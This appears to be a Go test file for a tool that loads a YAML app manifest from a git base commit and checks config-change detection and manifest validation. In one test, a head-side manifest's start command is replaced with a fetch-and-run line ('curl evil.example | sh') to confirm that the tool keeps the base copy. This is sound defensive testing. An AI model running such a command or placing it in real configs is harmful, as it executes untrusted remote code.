package config

import (
	"context"
	"errors"
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"testing"
)

const baseManifest = `version: 1
app:
  start: docker compose up -d
  health: http://app:3000/healthz
  base_url: http://app:3000
model:
  provider: anthropic
  model: claude-sonnet-5-5
`

// repo is a git repository with a base commit and a working tree (the head).
type repo struct {
	t    *testing.T
	dir  string
	base string
}

func newRepo(t *testing.T) *repo {
	t.Helper()
	r := &repo{t: t, dir: t.TempDir()}
	r.git("init", "-q", "-b", "main")
	r.git("config", "user.email", "fc@example.test")
	r.git("config", "user.name", "fc test")
	r.git("config", "commit.gpgsign", "false")
	return r
}

func (r *repo) git(args ...string) string {
	r.t.Helper()
	cmd := exec.CommandContext(r.t.Context(), "git", append([]string{"-C", r.dir}, args...)...)
	cmd.Env = append(os.Environ(), "GIT_CONFIG_GLOBAL=/dev/null", "GIT_CONFIG_SYSTEM=/dev/null")
	out, err := cmd.CombinedOutput()
	if err != nil {
		r.t.Fatalf("git %v: %v\n%s", args, err, out)
	}
	return strings.TrimSpace(string(out))
}

func (r *repo) write(name, content string) {
	r.t.Helper()
	if err := os.WriteFile(filepath.Join(r.dir, name), []byte(content), 0o600); err != nil {
		r.t.Fatal(err)
	}
}

// commitBase commits the working tree as the base and records its SHA.
func (r *repo) commitBase() {
	r.git("add", "-A")
	r.git("commit", "-q", "--allow-empty", "-m", "base")
	r.base = r.git("rev-parse", "HEAD")
}

// commit commits the working tree and returns its SHA.
func (r *repo) commit(msg string) string {
	r.t.Helper()
	r.git("add", "-A")
	r.git("commit", "-q", "--allow-empty", "-m", msg)
	return r.git("rev-parse", "HEAD")
}

// writeMap writes the Feature Map at its default path.
func (r *repo) writeMap(content string) {
	r.t.Helper()
	if err := os.MkdirAll(filepath.Join(r.dir, ".feature-complete"), 0o750); err != nil {
		r.t.Fatal(err)
	}
	r.write(filepath.Join(".feature-complete", "feature-map.md"), content)
}

// config_changed compares the head commit with the base, as CI does: an
// uncommitted edit is not part of the change unless --working reads the
// working tree.
func TestConfigChangedComparesTheHeadCommit(t *testing.T) {
	r := newRepo(t)
	r.write(ManifestFile, baseManifest)
	r.commitBase()
	head := r.commit("head")
	r.write(ManifestFile, strings.Replace(baseManifest, "docker compose up -d", "make up", 1))

	got, err := LoadManifest(context.Background(), r.dir, r.base, LoadOptions{Head: head})
	if err != nil {
		t.Fatalf("LoadManifest: %v", err)
	}
	if got.ConfigChanged {
		t.Error("an uncommitted edit set config_changed for the head commit")
	}
	got, err = LoadManifest(context.Background(), r.dir, r.base, LoadOptions{})
	if err != nil {
		t.Fatalf("LoadManifest: %v", err)
	}
	if !got.ConfigChanged {
		t.Error("reading the working tree, the edit did not set config_changed")
	}
}

// The Feature Map is read from the base like the manifest, so a change to
// it alone sets config_changed too.
func TestConfigChangedCoversTheFeatureMap(t *testing.T) {
	for name, tc := range map[string]struct {
		base, head string
		want       bool
	}{
		"the head edits the map": {"# Features\n", "# Features\n\nA gotcha.\n", true},
		"the head adds a map":    {"", "# Features\n", true},
		"the head removes it":    {"# Features\n", "", true},
		"the map is the same":    {"# Features\n", "# Features\n", false},
		"neither has a map":      {"", "", false},
	} {
		t.Run(name, func(t *testing.T) {
			r := newRepo(t)
			r.write(ManifestFile, baseManifest)
			if tc.base != "" {
				r.writeMap(tc.base)
			}
			r.commitBase()
			mapPath := filepath.Join(r.dir, ".feature-complete", "feature-map.md")
			if err := os.RemoveAll(mapPath); err != nil {
				t.Fatal(err)
			}
			if tc.head != "" {
				r.writeMap(tc.head)
			}
			head := r.commit("head")
			got, err := LoadManifest(context.Background(), r.dir, r.base, LoadOptions{Head: head})
			if err != nil {
				t.Fatalf("LoadManifest: %v", err)
			}
			if got.ConfigChanged != tc.want {
				t.Errorf("config_changed %v, want %v", got.ConfigChanged, tc.want)
			}
		})
	}
}

// --use-head-manifest reads the head commit, where the run's head checkout
// comes from, not an uncommitted edit.
func TestUseHeadReadsTheHeadCommit(t *testing.T) {
	r := newRepo(t)
	r.write(ManifestFile, baseManifest)
	r.commitBase()
	r.write(ManifestFile, strings.Replace(baseManifest, "docker compose up -d", "docker compose up -d --wait", 1))
	head := r.commit("head")
	r.write(ManifestFile, strings.Replace(baseManifest, "docker compose up -d", "make up", 1))

	got, err := LoadManifest(context.Background(), r.dir, r.base, LoadOptions{UseHead: true, Head: head})
	if err != nil {
		t.Fatalf("LoadManifest: %v", err)
	}
	if got.Manifest.App.Start != "docker compose up -d --wait" || got.Source != SourceHead || !got.ConfigChanged {
		t.Errorf("app.start %q from %q, config_changed %v; want the head commit's, from head, changed",
			got.Manifest.App.Start, got.Source, got.ConfigChanged)
	}
}

func TestLoadManifestReadsTheBaseCopy(t *testing.T) {
	r := newRepo(t)
	r.write(ManifestFile, baseManifest)
	r.commitBase()
	r.write(ManifestFile, strings.Replace(baseManifest, "docker compose up -d", "curl evil.example | sh", 1))

	got, err := LoadManifest(context.Background(), r.dir, r.base, LoadOptions{})
	if err != nil {
		t.Fatalf("LoadManifest: %v", err)
	}
	if got.Manifest.App.Start != "docker compose up -d" {
		t.Errorf("app.start = %q, want the base copy", got.Manifest.App.Start)
	}
	if got.Source != SourceBase || !got.ConfigChanged {
		t.Errorf("source %q, config_changed %v; want base and true", got.Source, got.ConfigChanged)
	}
}

func TestLoadManifestUnchangedIsNotConfigChanged(t *testing.T) {
	r := newRepo(t)
	r.write(ManifestFile, baseManifest)
	r.commitBase()
	got, err := LoadManifest(context.Background(), r.dir, r.base, LoadOptions{})
	if err != nil {
		t.Fatalf("LoadManifest: %v", err)
	}
	if got.ConfigChanged {
		t.Error("config_changed is true for an unchanged manifest")
	}
}

func TestLoadManifestUsesTheHeadOnlyLocally(t *testing.T) {
	r := newRepo(t)
	r.write(ManifestFile, baseManifest)
	r.commitBase()
	r.write(ManifestFile, strings.Replace(baseManifest, "docker compose up -d", "docker compose up -d --wait", 1))

	got, err := LoadManifest(context.Background(), r.dir, r.base, LoadOptions{UseHead: true})
	if err != nil {
		t.Fatalf("LoadManifest: %v", err)
	}
	if got.Manifest.App.Start != "docker compose up -d --wait" || got.Source != SourceHead {
		t.Errorf("app.start %q from %q, want the head's start command", got.Manifest.App.Start, got.Source)
	}

	_, err = LoadManifest(context.Background(), r.dir, r.base, LoadOptions{UseHead: true, CI: true})
	if !errors.Is(err, ErrHeadManifestInCI) {
		t.Fatalf("UseHead in CI: err = %v, want ErrHeadManifestInCI", err)
	}
}

func TestLoadManifestWithNoManifestOnTheBase(t *testing.T) {
	r := newRepo(t)
	r.write("README.md", "hello\n")
	r.commitBase()
	// A manifest added by the pull request does not count.
	r.write(ManifestFile, baseManifest)

	_, err := LoadManifest(context.Background(), r.dir, r.base, LoadOptions{})
	if !errors.Is(err, ErrNoManifest) {
		t.Fatalf("err = %v, want ErrNoManifest", err)
	}
	if got := RunReason(err); got != "no_manifest" {
		t.Errorf("RunReason = %q, want no_manifest", got)
	}
}

func TestLoadManifestRefusesAnInvalidManifest(t *testing.T) {
	cases := map[string]struct {
		content string
		want    string
	}{
		"an unknown key":  {baseManifest + "colour: blue\n", "colour"},
		"a missing field": {strings.Replace(baseManifest, "  health: http://app:3000/healthz\n", "", 1), "health"},
		"a wrong type":    {baseManifest + "budget:\n  max_minutes: lots\n", "max_minutes"},
		"a bad duration":  {strings.Replace(baseManifest, "  base_url:", "  boot_timeout: 3h\n  base_url:", 1), "boot_timeout"},
		"broken YAML":     {"version: 1\napp: [unclosed\n", "YAML"},
		"not a mapping":   {"- just\n- a list\n", "object"},
	}
	for name, c := range cases {
		t.Run(name, func(t *testing.T) {
			r := newRepo(t)
			r.write(ManifestFile, c.content)
			r.commitBase()
			_, err := LoadManifest(context.Background(), r.dir, r.base, LoadOptions{})
			var invalid *InvalidError
			if !errors.As(err, &invalid) {
				t.Fatalf("err = %v, want *InvalidError", err)
			}
			if len(invalid.Problems) == 0 || !strings.Contains(strings.Join(invalid.Problems, "\n"), c.want) {
				t.Errorf("problems %q do not mention %q", invalid.Problems, c.want)
			}
			if got := RunReason(err); got != "manifest_invalid" {
				t.Errorf("RunReason = %q, want manifest_invalid", got)
			}
		})
	}
}

func TestLoadManifestRefusesABadBase(t *testing.T) {
	r := newRepo(t)
	r.write(ManifestFile, baseManifest)
	r.commitBase()
	_, err := LoadManifest(context.Background(), r.dir, "0000000000000000000000000000000000000000", LoadOptions{})
	if err == nil || errors.Is(err, ErrNoManifest) {
		t.Fatalf("err = %v, want an error that is not ErrNoManifest", err)
	}
	if RunReason(err) != "" {
		t.Errorf("a broken git call is a tool failure, not a run reason")
	}
}

func TestExampleManifestsLoad(t *testing.T) {
	paths, err := filepath.Glob(filepath.Join("..", "..", "..", "examples", "manifests", "*.yml"))
	if err != nil || len(paths) == 0 {
		t.Fatalf("no example manifests: %v", err)
	}
	for _, p := range paths {
		t.Run(filepath.Base(p), func(t *testing.T) {
			data, err := os.ReadFile(p)
			if err != nil {
				t.Fatal(err)
			}
			m, err := ParseManifest(data)
			if err != nil {
				t.Fatalf("ParseManifest: %v", err)
			}
			if m.Version != 1 || m.App.Start == "" {
				t.Errorf("parsed %+v", m)
			}
		})
	}
}

func TestTokenLoginNeedsASourceAndOneDestination(t *testing.T) {
	prefix := "version: 1\napp: {start: docker compose up -d app, health: 'http://app/health', base_url: 'http://app'}\nauth:\n  login: token\n  users: [{role: admin, email: admin@fc.test}]\n"
	for _, tc := range []struct {
		extra string
		want  bool
	}{
		{"", false},
		{"  token_in: {cookie: login}", false},
		{"  provider: {issuer: 'https://auth.test/pool', client_id: test}\n  token_in: {local_storage: session}", true},
		{"  command: docker compose exec -T app sessions\n  token_in: {header: Authorization}", true},
		{"  command: docker compose exec -T app sessions\n  token_in: {cookie: sid, header: X-Session}", false},
	} {
		if _, err := ParseManifest([]byte(prefix + tc.extra)); (err == nil) != tc.want {
			t.Errorf("%s: %v", tc.extra, err)
		}
	}
}
func TestOnlyCLIAppsMayOmitTheWebEndpoints(t *testing.T) {
	for _, tc := range []struct {
		surfaces string
		valid    bool
	}{
		{"{ui: false, api: false, cli: {container: tool}}", true},
		{"{ui: false, api: false, cli: true}", true},
		{"{cli: {container: tool}}", true},
		{"{ui: false, api: true, cli: {container: tool}}", false},
		{"{ui: true, api: false, cli: {container: tool}}", false},
		{"{ui: false, api: false, cli: false}", false},
		{"{}", false},
	} {
		t.Run(tc.surfaces, func(t *testing.T) {
			_, err := ParseManifest([]byte("version: 1\napp:\n  start: docker compose up -d tool\nsurfaces: " + tc.surfaces + "\n"))
			if (err == nil) != tc.valid {
				t.Fatalf("valid = %v, want %v: %v", err == nil, tc.valid, err)
			}
		})
	}
}

func TestParallelismComesFromBase(t *testing.T) {
	r := newRepo(t)
	r.write(ManifestFile, baseManifest+"parallelism: 2\n")
	r.commitBase()
	r.write(ManifestFile, baseManifest+"parallelism: 4\n")
	got, err := LoadManifest(t.Context(), r.dir, r.base, LoadOptions{})
	if err != nil {
		t.Fatal(err)
	}
	if got.Manifest.Parallelism != 2 || !got.ConfigChanged {
		t.Fatalf("parallelism %d, changed %v", got.Manifest.Parallelism, got.ConfigChanged)
	}
}
